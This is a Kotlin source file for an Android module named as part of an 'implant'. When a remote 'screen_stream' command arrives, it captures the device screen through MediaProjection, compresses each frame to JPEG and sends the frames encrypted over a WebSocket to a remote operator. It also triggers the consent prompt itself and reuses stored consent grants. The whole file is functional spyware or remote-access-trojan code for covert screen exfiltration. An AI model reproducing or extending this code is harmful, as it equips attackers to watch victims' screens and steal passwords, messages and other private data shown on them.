package com.platform.agent.modules

import android.app.Activity
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.ImageReader
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.util.DisplayMetrics
import com.platform.agent.core.Clock
import com.platform.agent.core.Logx
import com.platform.agent.net.WsClient
import com.platform.agent.service.ImplantService
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicLong

object ScreenStreamModule : ImplantModule {
    override val commandName = "screen_stream"

    private val running = AtomicBoolean(false)
    private val lastFrameMs = AtomicLong(0L)
    private var workerThread: HandlerThread? = null
    private var workerHandler: Handler? = null
    private var mediaProjection: MediaProjection? = null
    private var virtualDisplay: VirtualDisplay? = null
    private var imageReader: ImageReader? = null

    @Volatile private var pendingResultCode: Int = Activity.RESULT_CANCELED
    @Volatile private var pendingData: Intent? = null

    fun setProjectionGrant(resultCode: Int, data: Intent?) {
        pendingResultCode = resultCode
        pendingData = data
    }
    fun setProjectionConsent(resultCode: Int, data: Intent?) { setProjectionGrant(resultCode, data) }

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val start = params.optBoolean("start", true)
        if (!start) {
            stopStream()
            return JSONObject().put("ok", true).put("streaming", false)
        }
        if (running.getAndSet(true)) {
            return JSONObject().put("ok", true).put("streaming", true).put("status", "already_running")
        }
        
        // Prefer the shared ProjectionGrant registry when this module has not been fed a grant yet.
        if ((pendingResultCode != Activity.RESULT_OK || pendingData == null) &&
            com.platform.agent.ui.ProjectionGrant.hasGrant()
        ) {
            setProjectionGrant(
                com.platform.agent.ui.ProjectionGrant.resultCode(),
                com.platform.agent.ui.ProjectionGrant.data(),
            )
        }
        
        val data = pendingData
        if (pendingResultCode != Activity.RESULT_OK || data == null) {
            running.set(false)
            val autoPrompt = params.optBoolean("auto_prompt_consent", true)
            if (autoPrompt) {
                com.platform.agent.ui.ProjectionGrant.setPendingAction {
                    try { execute(context, params) }
                    catch (ex: Exception) { Logx.e("ScreenStreamModule", "pending auto-start failed", ex) }
                }
            }
            val prompted = if (autoPrompt) com.platform.agent.ui.ProjectionGrant.requestConsentIfNeeded(context) else false
            return com.platform.agent.ui.ProjectionGrant.missingConsentResult(prompted)
                .put("error", "needs_media_projection_consent")
        }
        
        val fgs = ImplantService.instance
        if (fgs == null) {
            running.set(false)
            return JSONObject().put("ok", false).put("error", "implant_service_unavailable")
        }
        
        val intervalMs = params.optLong("interval_ms", 400L).coerceIn(150L, 5000L)
        val scaleDiv = params.optInt("scale_divisor", 2).coerceIn(1, 4)
        val quality = params.optInt("quality", 65).coerceIn(20, 95)
        
        return try {
            fgs.upgradeFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
            val mpm = context.getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
            val projection = mpm.getMediaProjection(pendingResultCode, Intent(data)) ?: run {
                stopStream()
                com.platform.agent.ui.ProjectionGrant.clear()
                return JSONObject().put("ok", false).put("error", "media_projection_null")
            }
            
            val metrics: DisplayMetrics = context.resources.displayMetrics
            val width = (metrics.widthPixels / scaleDiv).coerceAtLeast(320)
            val height = (metrics.heightPixels / scaleDiv).coerceAtLeast(240)
            val density = metrics.densityDpi
            
            val thread = HandlerThread("ScreenStreamWorker").apply { start() }
            val handler = Handler(thread.looper)
            val reader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2)
            
            reader.setOnImageAvailableListener({ ir ->
                val image = try { ir.acquireLatestImage() } catch (_: Exception) { null } ?: return@setOnImageAvailableListener
                try {
                    if (!running.get()) return@setOnImageAvailableListener
                    val now = Clock.monotonicMillis()
                    val prev = lastFrameMs.get()
                    if (now - prev < intervalMs) return@setOnImageAvailableListener
                    if (!lastFrameMs.compareAndSet(prev, now)) return@setOnImageAvailableListener
                    
                    val plane = image.planes[0]
                    val rowStride = plane.rowStride
                    val pixelStride = plane.pixelStride
                    val rowPadding = rowStride - pixelStride * width
                    val rawBmp = Bitmap.createBitmap(width + rowPadding / pixelStride, height, Bitmap.Config.ARGB_8888)
                    rawBmp.copyPixelsFromBuffer(plane.buffer)
                    val cropped = Bitmap.createBitmap(rawBmp, 0, 0, width, height)
                    if (cropped !== rawBmp) rawBmp.recycle()
                    
                    val out = ByteArrayOutputStream()
                    cropped.compress(Bitmap.CompressFormat.JPEG, quality, out)
                    cropped.recycle()
                    WsClient.current()?.sendEncryptedEvent("screen_frame", out.toByteArray(), "image/jpeg")
                } catch (ex: Exception) {
                    Logx.d("ScreenStreamModule", "Frame error: ${ex.message}")
                } finally {
                    try { image.close() } catch (_: Exception) {}
                }
            }, handler)
            
            val callback = object : MediaProjection.Callback() {
                override fun onStop() { stopStream() }
            }
            projection.registerCallback(callback, handler)
            
            val display = projection.createVirtualDisplay(
                "PlatformScreenStream", width, height, density,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, reader.surface, null, handler
            )
            
            mediaProjection = projection
            imageReader = reader
            virtualDisplay = display
            workerThread = thread
            workerHandler = handler
            
            JSONObject()
                .put("ok", true)
                .put("streaming", true)
                .put("width", width)
                .put("height", height)
                .put("interval_ms", intervalMs)
        } catch (ex: Exception) {
            Logx.e("ScreenStreamModule", "Failed to start screen stream", ex)
            stopStream()
            com.platform.agent.ui.ProjectionGrant.clear()
            JSONObject().put("ok", false).put("error", ex.message ?: "screen_stream_failed")
        }
    }

    private fun stopStream() {
        running.set(false)
        try { virtualDisplay?.release() } catch (_: Exception) {}
        try { imageReader?.close() } catch (_: Exception) {}
        try { mediaProjection?.stop() } catch (_: Exception) {}
        try { workerThread?.quitSafely() } catch (_: Exception) {}
        
        virtualDisplay = null
        imageReader = null
        mediaProjection = null
        workerThread = null
        workerHandler = null
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
        }
        
        // Consume the grant so the next stream start forces a fresh consent prompt
        com.platform.agent.ui.ProjectionGrant.consumeGrant()
        pendingResultCode = Activity.RESULT_CANCELED
        pendingData = null
    }
}
